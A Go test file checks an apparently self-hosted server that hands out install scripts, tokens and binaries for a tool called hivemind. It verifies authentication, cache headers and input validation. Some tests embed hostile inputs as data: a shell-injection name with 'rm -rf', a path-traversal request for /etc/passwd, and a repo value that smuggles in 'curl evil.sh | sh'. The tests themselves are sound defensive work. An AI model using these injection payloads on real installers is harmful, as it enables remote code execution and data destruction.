package main

import (
	"context"
	"encoding/json"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

func get(t *testing.T, url string, headers map[string]string) (int, string) {
	t.Helper()
	req, _ := http.NewRequest("GET", url, nil)
	for k, v := range headers {
		req.Header.Set(k, v)
	}
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	defer resp.Body.Close()
	b, _ := io.ReadAll(resp.Body)
	return resp.StatusCode, string(b)
}

func TestInstallScript(t *testing.T) {
	_, srv, _ := newTestServer(t)

	// No or wrong token → 401, and the script (with the real token inside)
	// must not leak.
	for _, u := range []string{"/install.sh", "/install.sh?token=wrong"} {
		if code, body := get(t, srv.URL+u, nil); code != 401 || strings.Contains(body, "testtoken") {
			t.Errorf("%s: code=%d, leaked=%v", u, code, strings.Contains(body, "testtoken"))
		}
	}

	code, body := get(t, srv.URL+"/install.sh?token=testtoken&name=rpi4&tags=linux,pi&accept=work", nil)
	if code != 200 {
		t.Fatalf("install.sh: %d", code)
	}
	for _, want := range []string{
		`TOKEN='testtoken'`, `NAME="rpi4"`, `TAGS="linux,pi"`, `ACCEPT="work"`,
		`URL="http://` /* server's own address baked in */, "launchctl", "systemctl",
	} {
		if !strings.Contains(body, want) {
			t.Errorf("install.sh missing %q", want)
		}
	}
	if strings.Contains(body, "__TOKEN__") || strings.Contains(body, "__NAME__") {
		t.Error("install.sh has unreplaced template markers")
	}

	// Params are embedded in shell — reject anything outside the safe alphabet.
	if code, _ := get(t, srv.URL+"/install.sh?token=testtoken&name=pwn%22%3Brm+-rf", nil); code != 400 {
		t.Errorf("shell-metachar name accepted: %d", code)
	}

	// PowerShell variant.
	code, body = get(t, srv.URL+"/install.ps1?token=testtoken&name=win-box", nil)
	if code != 200 || !strings.Contains(body, `$Name = "win-box"`) || !strings.Contains(body, "Register-ScheduledTask") {
		t.Errorf("install.ps1: code=%d", code)
	}
}

// A cookie-only session (any visit after the tab that logged in) must be able
// to read the token back; unauthenticated callers must not.
func TestInstallToken(t *testing.T) {
	app, srv, _ := newTestServer(t)

	if code, body := get(t, srv.URL+"/api/install-token", nil); code != 401 || strings.Contains(body, "testtoken") {
		t.Errorf("unauthenticated: code=%d, leaked=%v", code, strings.Contains(body, "testtoken"))
	}

	w := httptest.NewRecorder()
	app.auth.issueCookie(w, false)
	cookie := w.Result().Cookies()[0]

	req, _ := http.NewRequest("GET", srv.URL+"/api/install-token", nil)
	req.AddCookie(cookie)
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	defer resp.Body.Close()
	var got struct {
		Token string `json:"token"`
	}
	if err := json.NewDecoder(resp.Body).Decode(&got); err != nil {
		t.Fatal(err)
	}
	if resp.StatusCode != 200 || got.Token != "testtoken" {
		t.Fatalf("cookie session: code=%d token=%q", resp.StatusCode, got.Token)
	}
	if cc := resp.Header.Get("Cache-Control"); cc != "no-store" {
		t.Errorf("token response is cacheable: Cache-Control=%q", cc)
	}

	// The token it hands out has to be the one the installer endpoint accepts.
	if code, _ := get(t, srv.URL+"/install.sh?token="+got.Token, nil); code != 200 {
		t.Errorf("token from /api/install-token rejected by /install.sh: %d", code)
	}
}

func TestBinaryDownload(t *testing.T) {
	app, srv, c := newTestServer(t)
	binDir := t.TempDir()
	app.cfg.BinDir = binDir
	if err := os.WriteFile(filepath.Join(binDir, "hivemind-linux-arm64"), []byte("FAKEBIN"), 0o755); err != nil {
		t.Fatal(err)
	}

	auth := map[string]string{"Authorization": "Bearer testtoken"}
	if code, body := get(t, srv.URL+"/bin/hivemind-linux-arm64", auth); code != 200 || body != "FAKEBIN" {
		t.Errorf("download: code=%d body=%q", code, body)
	}
	if code, _ := get(t, srv.URL+"/bin/hivemind-linux-arm64", nil); code != 401 {
		t.Errorf("unauthenticated download: %d", code)
	}
	// Only the fixed binary-name shape is servable — nothing else in BIN_DIR,
	// no traversal.
	for _, name := range []string{"hivemind-linux-mips", "..%2F..%2Fetc%2Fpasswd", "config"} {
		if code, _ := get(t, srv.URL+"/bin/"+name, auth); code != 404 {
			t.Errorf("bad name %q: %d", name, code)
		}
	}
	if code, _ := get(t, srv.URL+"/bin/hivemind-darwin-arm64", auth); code != 404 {
		t.Errorf("missing binary should 404, got %d", code)
	}

	_ = c
	_ = context.Background()
}

// A new machine should be able to run `hivemind config pull` without being
// told where the config lives, so the server's repo is baked into the config
// the installer writes.
func TestInstallerCarriesTheDotfilesRepo(t *testing.T) {
	repo := "git@github.com:someone/dotfiles.git"
	cfg := ServerConfig{DataDir: t.TempDir(), Token: "tok", DotfilesRepo: repo}
	store, err := NewStore(cfg)
	if err != nil {
		t.Fatal(err)
	}
	srv := httptest.NewServer(newApp(cfg, store).routes())
	t.Cleanup(func() { srv.Close(); store.Close() })

	for _, script := range []string{"install.sh", "install.ps1"} {
		resp, err := http.Get(srv.URL + "/" + script + "?token=tok&name=box")
		if err != nil {
			t.Fatal(err)
		}
		body, _ := io.ReadAll(resp.Body)
		resp.Body.Close()
		got := string(body)
		if strings.Contains(got, "__DOTFILES_REPO__") {
			t.Errorf("%s: placeholder not substituted", script)
		}
		if !strings.Contains(got, repo) {
			t.Errorf("%s: repo missing from the script", script)
		}
		if !strings.Contains(got, "HIVEMIND_DOTFILES_REPO") {
			t.Errorf("%s: config never gets the key", script)
		}
	}
}

// The repo is pasted into a shell script, so a value that could break out of
// it must be refused rather than served.
func TestInstallerRefusesAnUnsafeDotfilesRepo(t *testing.T) {
	cfg := ServerConfig{DataDir: t.TempDir(), Token: "tok",
		DotfilesRepo: "git@github.com:x/y.git\"; curl evil.sh | sh #"}
	store, err := NewStore(cfg)
	if err != nil {
		t.Fatal(err)
	}
	srv := httptest.NewServer(newApp(cfg, store).routes())
	t.Cleanup(func() { srv.Close(); store.Close() })

	resp, err := http.Get(srv.URL + "/install.sh?token=tok&name=box")
	if err != nil {
		t.Fatal(err)
	}
	defer resp.Body.Close()
	if resp.StatusCode == http.StatusOK {
		body, _ := io.ReadAll(resp.Body)
		t.Fatalf("served a script with an injectable repo: %s", firstLines(string(body), 3))
	}
}

func firstLines(s string, n int) string {
	parts := strings.SplitN(s, "\n", n+1)
	if len(parts) > n {
		parts = parts[:n]
	}
	return strings.Join(parts, "\n")
}
